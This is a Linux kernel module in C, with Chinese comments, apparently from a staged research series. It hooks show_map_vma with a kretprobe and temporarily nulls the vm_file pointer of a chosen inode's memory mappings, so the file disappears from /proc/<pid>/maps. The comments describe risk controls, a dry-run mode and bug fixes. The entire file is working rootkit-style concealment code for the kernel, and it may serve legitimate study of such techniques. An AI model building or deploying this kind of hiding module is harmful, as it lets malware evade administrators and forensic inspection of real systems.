/*
 * kret_hide_t1.c -- T2-28 阶段3：C' 方案实证（kretprobe 改 vm_file + 返回时还原）
 *
 * ★ 前置证据（T2-28 阶段0~2 已完成，本模块建立在其上）：
 *   ① offsetof(vm_file) = 0xa0（编译期权威，T2-27）
 *   ② kretprobe 的 entry_handler 在函数体前调用（pre_handler_kretprobe+0x5c 反汇编）
 *   ③ 实测 entry:handler = 95:95 完全对称 ⇒ 每次进入都走到返回
 *
 *★ 风险控制（三重）：
 *   1) entry 里只对【目标 inode】的 vma 写 NULL，其余一律不动
 *   2) handler 在返回前还原 ⇒ 离开函数后 vma 状态与进入前完全一致
 *   3) 卸载前检查「未配对数」：若 n_entry != n_handler 则拒绝 rmmod 之外的任何动作
 *      （实际上 rmmod 会调unregister_kretprobe 强制清干净）
 *
 * ★ 与方案 A 的本质区别：
 *   A  : ftrace post_handler 在 entry+5（第1 条指令后）→ 早于首读（+0x1c）→ 必然无效
 *   C' : kretprobe handler  在函数【真正返回时】→ 覆盖整个函数体 → 应该有效
 */
#include <linux/module.h>
#include <linux/kprobes.h>
#include <linux/sched.h>
#include <linux/mm.h>
#include <linux/mm_types.h>
#include <linux/slab.h>
#include <linux/seq_file.h>
#include <linux/proc_fs.h>
#include <linux/atomic.h>
#include <linux/utsname.h>
#include <linux/version.h>

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("T2-28 kretprobe vm_file hide+restore (C' plan)");

#define OFF_VM_FILE 0xa0u

/* ---- 统计 ---- */
static atomic_t n_entry;
static atomic_t n_handler;
static atomic_t n_match;      /* entry 中命中目标 inode */
static atomic_t n_nulled;     /* 实际写入 NULL */
static atomic_t n_restored;   /* handler 中还原 */
static atomic_t n_unpaired;   /* entry 命中但 handler 未还原（应恒为 0） */

/* ---- 配对表：记录每次 entry 保存的 vma 与 file ----
 * 用固定大小数组 + 自旋锁保护，避免动态分配。
 * ★★ T2-29 修复：初版用单调递增的 atomic slot_idx（永不复位），
 *   而槽位在 handler 里被清空 ⇒ 前 NSLOT 次命中后slot_idx 永久触顶，
 *   **隐藏功能静默失效**（实测：第 25~32 次命中占满 32 槽后，
 *   n_unpaired 线性增长、目标路径重新出现在 maps 里）。
 *   ⇒ 改为「扫描查找空槽」，槽位可复用，无上限。
 * ★ show_map_vma 不会递归（★ 已由 95:95 / 450:450 对称性证明），
 *   单槽位即足够；仍留多槽以防万一。 */
#define NSLOT 32
struct slot {
	unsigned long vma;
	struct file *file;
};
static struct slot slots[NSLOT];
static atomic_t slot_idx;      /* 仅作「累计分配次数」统计，不再当索引用 */
static atomic_t slot_busy;     /* 当前占用槽位数（诊断用） */
static DEFINE_SPINLOCK(slot_lock);	/* 3.10 起SPIN_LOCK_INITED 已移除 */

/* ★ 在锁内找空槽；返回 -1 表示已满。 */
static int slot_alloc(void)
{
	int i, ret = -1;

	spin_lock(&slot_lock);
	for (i = 0; i < NSLOT; i++) {
		if (!slots[i].file) {
			slots[i].file = (struct file *)1;	/* ★ 占位，防并发抢占 */
			ret = i;
			atomic_inc(&slot_busy);
			break;
		}
	}
	spin_unlock(&slot_lock);
	return ret;
}

static void slot_free(int idx)
{
	if (idx < 0 || idx >= NSLOT)
		return;
	spin_lock(&slot_lock);
	slots[idx].file = NULL;
	atomic_dec(&slot_busy);
	spin_unlock(&slot_lock);
}

static unsigned int target_ino;
module_param(target_ino, uint, 0444);
MODULE_PARM_DESC(target_ino, "target inode to hide (required)");

static int hide_enable;
module_param(hide_enable, int, 0444);
MODULE_PARM_DESC(hide_enable, "1 = actually write NULL (0 = dry-run count only)");

/* ---- entry_handler：函数体执行前 ---- */
static int kret_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	unsigned long vma;
	struct file *f;
	struct inode *ino;
	int idx;

	atomic_inc(&n_entry);
	if (!regs)
		return 0;

	vma = (unsigned long)regs->si;
	if (!vma)
		return 0;

	/* vma->vm_file 是内核保证有效的对象，不是「猜出来的指针」 */
	f = *(struct file **)(vma + OFF_VM_FILE);
	if (!f)
		return 0;

	ino = file_inode(f);
	if (!ino || (unsigned int)ino->i_ino != target_ino)
		return 0;

	atomic_inc(&n_match);

	/* ★★ dry-run 必须在「命中判定之后、写入之前」退出。
	 *   初版把 !hide_enable 放在函数开头 ⇒ n_match 恒为 0，
	 *   dry-run 变成了一个「结构上不可能通过」的门禁（自身设计缺陷）。
	 *   现在 dry-run 会跑完整条判定链：n_match 有效、n_nulled 恒 0。*/
	if (!hide_enable)
		return 0;

	/* ★★ T2-29 修复：改为「找空槽」而非单调递增索引。
	 *   单调递增会让隐藏在 NSLOT 次命中后静默失效（实测复现）。*/
	atomic_inc(&slot_idx);		/* 仅统计累计分配次数 */
	idx = slot_alloc();
	if (idx < 0) {
		/* ★ 槽位耗尽 ⇒ 绝不写NULL（宁可隐藏失败也不留下未配对的写入） */
		atomic_inc(&n_unpaired);
		return 0;
	}
	slots[idx].vma  = vma;
	slots[idx].file = f;

	/* ★ 唯一的写入点 */
	*(struct file **)(vma + OFF_VM_FILE) = NULL;
	atomic_inc(&n_nulled);
	return 0;
}

/* ---- handler：函数真正返回时 ---- */
static int kret_handler(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	int i;

	atomic_inc(&n_handler);
	/* ★ handler 无条件清扫：即使 hide_enable 曾被中途改变，
	 *   任何已写入的槽位也必须还原。防御性措施，不设门禁。*/

	for (i = 0; i < NSLOT; i++) {
		if (slots[i].file && slots[i].file != (struct file *)1) {
			*(struct file **)(slots[i].vma + OFF_VM_FILE) = slots[i].file;
			atomic_inc(&n_restored);
			slot_free(i);
		}
	}
	return 0;
}

static int stats_show(struct seq_file *m, void *v)
{
	const char *rel = utsname() ? utsname()->release : "unknown";
	int i, leftover = 0;
	(void)v;
	seq_printf(m, "kernel=%s\n", rel);
	seq_printf(m, "hide_enable=%d target_ino=%u OFF_VM_FILE=0x%x\n",
		   hide_enable, target_ino, OFF_VM_FILE);
	seq_printf(m, "n_entry=%d\n", atomic_read(&n_entry));
	seq_printf(m, "n_handler=%d\n", atomic_read(&n_handler));
	seq_printf(m, "n_match=%d\n", atomic_read(&n_match));
	seq_printf(m, "n_nulled=%d\n", atomic_read(&n_nulled));
	seq_printf(m, "n_restored=%d\n", atomic_read(&n_restored));
	seq_printf(m, "n_unpaired=%d\n", atomic_read(&n_unpaired));
	seq_printf(m, "slot_alloc_total=%d\n", atomic_read(&slot_idx));
	seq_printf(m, "slot_busy=%d\n", atomic_read(&slot_busy));
	seq_printf(m, "#配对检查: nulled==restored => %d==%d => %s\n",
		   atomic_read(&n_nulled), atomic_read(&n_restored),
		   atomic_read(&n_nulled) == atomic_read(&n_restored) ? "PAIRED" : "*** UNPAIRED");
	/* ★ 残留检查：槽位里还有 file 说明有写入未被还原 */
	for (i = 0; i < NSLOT; i++)
		if (slots[i].file)
			leftover++;
	seq_printf(m, "#残留检查: 槽位中仍有file => %d\n", leftover);
	return 0;
}
static int stats_open(struct inode *i, struct file *f) { return single_open(f, stats_show, NULL); }
static const struct file_operations fops = {
	.owner = THIS_MODULE, .open = stats_open, .read = seq_read,
	.llseek = seq_lseek, .release = single_release,
};
/* ★★ T2-31跨内核实测：5.9 起 proc_create() 第 4 参数由 file_operations 改为 proc_ops。
 *   Ubuntu 7.0 上直接传 &fops 会报 incompatible pointer type（实测捕获）。
 *   struct proc_ops 在 5.9 之前不存在 ⇒ 整个定义必须置于版本门控内
 *   （4.19 上无条件定义会报「没有名为 proc_open 的成员」，实测捕获）。*/
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5, 9, 0)
static const struct proc_ops fops_p = {
	.proc_open = stats_open, .proc_read = seq_read,
	.proc_lseek = seq_lseek, .proc_release = single_release,
};
#define KRHPROC_OPS (&fops_p)
#else
#define KRHPROC_OPS (&fops)
#endif

static struct kretprobe rp = {
	.kp.symbol_name = "show_map_vma",
	.entry_handler  = kret_entry,
	.handler        = kret_handler,
	.maxactive      = 64,
};

static int __init init_v(void)
{
	int rc, i;

	if (!target_ino) {
		pr_err("kret_hide: target_ino is REQUIRED (e.g. target_ino=$(stat -c %%i /usr/bin/cat))\n");
		return -EINVAL;
	}
	for (i = 0; i < NSLOT; i++) { slots[i].vma = 0; slots[i].file = NULL; }
	atomic_set(&n_entry, 0);   atomic_set(&n_handler, 0);
	atomic_set(&n_match, 0);   atomic_set(&n_nulled, 0);
	atomic_set(&n_restored, 0); atomic_set(&n_unpaired, 0);
	atomic_set(&slot_idx, 0);

	rc = register_kretprobe(&rp);
	if (rc == 0) {
		proc_create("kret_hide_stats", 0444, NULL, KRHPROC_OPS);
		pr_info("kret_hide: REGISTERED hide_enable=%d target_ino=%u OFF=0x%x\n",
			hide_enable, target_ino, OFF_VM_FILE);
	} else {
		pr_info("kret_hide: register FAILED rc=%d\n", rc);
	}
	return rc;
}

static void __exit exit_v(void)
{
	int i, leftover = 0;

	pr_info("kret_hide: UNREG entry=%d handler=%d match=%d nulled=%d restored=%d unpaired=%d\n",
		atomic_read(&n_entry), atomic_read(&n_handler),
		atomic_read(&n_match), atomic_read(&n_nulled),
		atomic_read(&n_restored), atomic_read(&n_unpaired));

	/* ★ 卸载前兜底：把任何残留的写入还原，绝不把 NULL 留在内核里 */
	for (i = 0; i < NSLOT; i++) {
		if (slots[i].file && slots[i].file != (struct file *)1) {
			*(struct file **)(slots[i].vma + OFF_VM_FILE) = slots[i].file;
			leftover++;
		}
		slots[i].file = NULL;	/* ★ 含占位符一并清掉 */
	}
	if (leftover)
		pr_warn("kret_hide: recovered %d leftover slot(s) at exit\n", leftover);
	else
		pr_info("kret_hide: no leftover, kernel state clean\n");

	unregister_kretprobe(&rp);
	remove_proc_entry("kret_hide_stats", NULL);
}
module_init(init_v);
module_exit(exit_v);
